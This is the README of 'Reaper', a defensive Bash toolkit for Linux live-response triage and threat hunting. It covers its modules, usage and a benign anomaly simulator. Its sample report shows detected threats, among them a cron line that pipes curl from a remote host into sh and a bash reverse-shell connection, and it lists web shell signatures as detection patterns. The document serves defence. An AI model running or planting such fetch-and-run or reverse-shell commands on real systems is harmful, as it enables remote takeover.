# Reaper

> **Agentless Linux Live-Response Triage & Post-Exploitation Threat Hunting Toolkit**

[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](LICENSE)
[![Shell: Bash](https://img.shields.io/badge/Shell-Bash%204%2B-green.svg)](https://www.gnu.org/software/bash/)
[![Platform: Linux](https://img.shields.io/badge/Platform-Linux-blue.svg)](https://kernel.org)
[![Category: Blue Team / DFIR](https://img.shields.io/badge/Category-Blue%20Team%20%7C%20DFIR-red.svg)](#)

**Reaper** is a lightweight, agentless Linux live-response and threat-hunting toolkit written in pure Bash. Designed for incident responders, SOC analysts, and system administrators, Reaper automates forensic artifact extraction and anomaly detection across running processes, network sockets, persistence hooks, and system configurations—without installing external daemons or heavy runtime dependencies.

---

## Threat Model & Operational Scope

In production security operations, no single tool fits all scenarios. Reaper is purpose-built for scenarios where deploying a commercial EDR agent is impractical, forbidden, or too late:

```
+-----------------------------------------------------------------------------------+
|                                OPERATIONAL SCOPE                                  |
+-----------------------------------------------------------------------------------+
|  [+] PRIMARY USE CASES                            [-] EXPLICIT NON-GOALS            |
|  ────────────────────                             ─────────────────────           |
|  • Emergency incident response triage             • Continuous kernel event       |
|  • Air-gapped or unmonitored Linux servers          streaming (eBPF / auditd)     |
|  • Commodity malware & cryptominer discovery      • Deep memory dump acquisition  |
|  • Collegiate Cyber Defense (CCDC) & CTF defense    (use LiME / Volatility)       |
|  • Baseline audits for minimal VPS / homelabs     • Kernel-mode LKM rootkit       |
|  • Rapid staging before full forensic imaging       detection (if syscalls hooked)|
+-----------------------------------------------------------------------------------+
```

### Detection Strengths vs. Known Limitations

| Capability | How Reaper Detects It | Real-World Tradeoff & Limitations |
| :--- | :--- | :--- |
| **Unlinked In-Memory Binaries** | Queries `/proc/[0-9]*/exe` via `readlink` looking for ` (deleted)` tags. | Highly effective against commodity droppers that delete themselves from `/tmp`. May flag legitimate long-running daemons after package updates before service restart. |
| **Web Shells & RCE Spawns** | Scans `ps -ef` for shell/interpreter binaries (`bash`, `nc`, `python`) spawned under web-server UIDs (`www-data`, `nginx`, `apache`). | Rapidly flags unauthorized web compromise; does not detect in-process module-based execution that avoids spawning subshells. |
| **Persistence Mechanisms** | Recursively audits `/etc/cron*`, `/var/spool/cron`, systemd service unit `ExecStart` directives, and `.bashrc` profile hooks. | Detects standard cron/service hooks; custom timer units or unconventional file triggers require manual analyst inspection. |
| **Userland Rootkits & Tampering** | Audits `/etc/ld.so.preload` and verifies core system package checksums via `dpkg -V` and `rpm -Va`. | Detects shared-library injection and modified system binaries (`ps`, `ls`, `login`); cannot detect kernel-space (Ring 0) rootkits hiding from userspace. |
| **Network Sockets & Reverse Shells** | Queries `ss` / `netstat` for sockets bound to common offensive ports and flags active connections tied to shell processes. | Catches common reverse shells; adversaries tunneling C2 over port 443 (HTTPS) or DNS require deep packet inspection / proxy telemetry. |

---

## Module Architecture

Reaper executes a modular telemetry collection pipeline:

| Module | Script File | Target Artifacts & Detection Logic |
| :--- | :--- | :--- |
| **System Info Baseline** | `modules/system_info.sh` | Host identity, kernel version, uptime, user accounts, and passwordless root accounts. |
| **Process & Memory Analysis** | `modules/process_analysis.sh` | In-memory deleted executables (`/proc/*/exe`), web-user shell parentage, CPU miner anomalies (`>50%`), and masqueraded process names (`.` or space prefixes). |
| **Network Forensics** | `modules/network_forensics.sh` | Active/listening TCP/UDP sockets, shell-bound network connections, promiscuous interfaces (sniffers), and static `/etc/hosts` redirects. |
| **Authentication Audit** | `modules/auth_analysis.sh` | SSH authentication logs, sudoers passwordless rules (`NOPASSWD`), and `.ssh/authorized_keys` permission integrity across all users. |
| **Persistence Detection** | `modules/persistence_detection.sh` | All user and system crontabs, user-defined systemd service units, and global `/etc/profile.d/` shell execution hooks. |
| **Filesystem Hunting** | `modules/filesystem_hunt.sh` | World-writable directories, SUID/SGID binaries, hidden directories in `/tmp` and `/dev/shm`, and recent executable modifications. |
| **Malware & Web Shells** | `modules/malware_ioc.sh` | Web-root regex signatures (`eval(base64_decode`, `system($_GET)`), known web shell filenames, and encoded base64 process execution. |
| **Privilege Escalation Audit** | `modules/privesc_analysis.sh` | Linux ambient capabilities (`cap_setuid`), SUID GTFObins audit, Docker/LXD group memberships, and NFS `no_root_squash` mounts. |
| **Rootkit & Kernel Check** | `modules/rootkit_check.sh` | `/etc/ld.so.preload` inspection, `/proc/modules` known rootkit signatures (Diamorphine, Reptile), and package manager binary verification (`dpkg -V` / `rpm -Va`). |
| **IOC Hunting Engine** | `modules/ioc_hunt.sh` | Computes SHA-256 hashes of running binaries against `iocs/malicious_hashes.txt` and cross-references active connections against `iocs/malicious_ips.txt`. |
| **Live Monitor Console** | `modules/live_monitor.sh` | Real-time console tracking of CPU load, memory utilization, listening socket counts, and tailed authentication log events. |

---

## Repository Directory Structure

```
Reaper/
├── reaper.sh                 # Master CLI orchestrator & interactive dashboard
├── install.sh                # Environment dependency verification helper
├── LICENSE                   # MIT License
├── README.md                 # Technical documentation & operational guide
├── baseline/                 # Host baseline snapshot files
├── reports/                  # Timestamped plain-text and structured JSON scan outputs
├── logs/                     # Execution audit logs
├── iocs/                     # Threat intelligence indicator blacklists
│   ├── malicious_hashes.txt  # Blacklisted SHA-256 process hashes
│   └── malicious_ips.txt     # Blacklisted C2 IPv4 addresses
├── tools/                    # Support utilities & automation scripts
│   ├── generate_baseline.sh  # Baseline state snapshot generator
│   ├── quick_triage.sh       # Fast SIEM-friendly CLI triage utility
│   └── demo_test.sh          # Benign anomaly generator for validation
└── modules/                  # Modular hunting engines
    ├── system_info.sh
    ├── process_analysis.sh
    ├── network_forensics.sh
    ├── auth_analysis.sh
    ├── persistence_detection.sh
    ├── filesystem_hunt.sh
    ├── malware_ioc.sh
    ├── privesc_analysis.sh
    ├── rootkit_check.sh
    ├── live_monitor.sh
    └── ioc_hunt.sh
```

---

## Usage Guide

### Prerequisites
Reaper requires a standard Linux distribution (Ubuntu, Debian, RHEL, CentOS, Rocky, Alpine) with Bash 4.0+ and root privileges (`sudo`):
```bash
sudo ./install.sh
```

### 1. Interactive Console Mode
Launches the curses-style terminal dashboard menu to execute individual modules or targeted sweeps:
```bash
sudo ./reaper.sh
```

### 2. Headless Full Sweep (Ideal for Cron or Automated Scans)
Executes all detection modules non-interactively and writes reports to `reports/`:
```bash
sudo ./reaper.sh --all
```

### 3. Fast SIEM Triage Mode
Executes a rapid, lightweight triage check designed for forwarding directly into SIEM pipelines:
```bash
sudo ./reaper.sh --triage
```

---

## Anomaly Simulation & Detection Verification

Reaper includes a benign threat simulator (`demo_test.sh`) to safely generate observable artifacts (benign `/tmp` executables, cron entries, mock base64 parameters) and verify detector response:

```bash
# 1. Spin up temporary benign anomalies
sudo ./tools/demo_test.sh --start

# 2. Run Reaper scan to observe findings
sudo ./reaper.sh --triage

# 3. Clean up all temporary modifications cleanly
sudo ./tools/demo_test.sh --cleanup
```

---

## Sample Triage Output

```
=============================================================================
  REAPER - LINUX THREAT HUNTING & LIVE TRIAGE REPORT
=============================================================================
[+] Target Host : target-srv01 (Linux 6.8.0-45-generic x86_64)
[+] Scan Time   : 2026-11-24 02:40:15 UTC
[+] Run Mode    : SIEM Quick Triage

[!] HIGH     : Deleted executables running in memory detected:
               -> /tmp/.miner (deleted) [PID: 4192]
[!] CRITICAL : Active network connections associated with shell or interpreter binaries:
               -> tcp  ESTAB  0  0  192.168.56.101:43920 -> 198.51.100.14:4444 (users:(("bash",pid=4210,fd=3)))
[!] HIGH     : Suspicious crontab entry detected in /etc/cron.d/sync_service:
               -> * * * * * root /bin/bash -c "curl -s http://198.51.100.14/beacon | sh"
[+] SUCCESS  : /etc/ld.so.preload is not present (normal configuration).
[+] SUCCESS  : Critical system package binaries passed integrity checks (dpkg -V).
=============================================================================
```

---

## License

Distributed under the MIT License. See [LICENSE](LICENSE) for details.
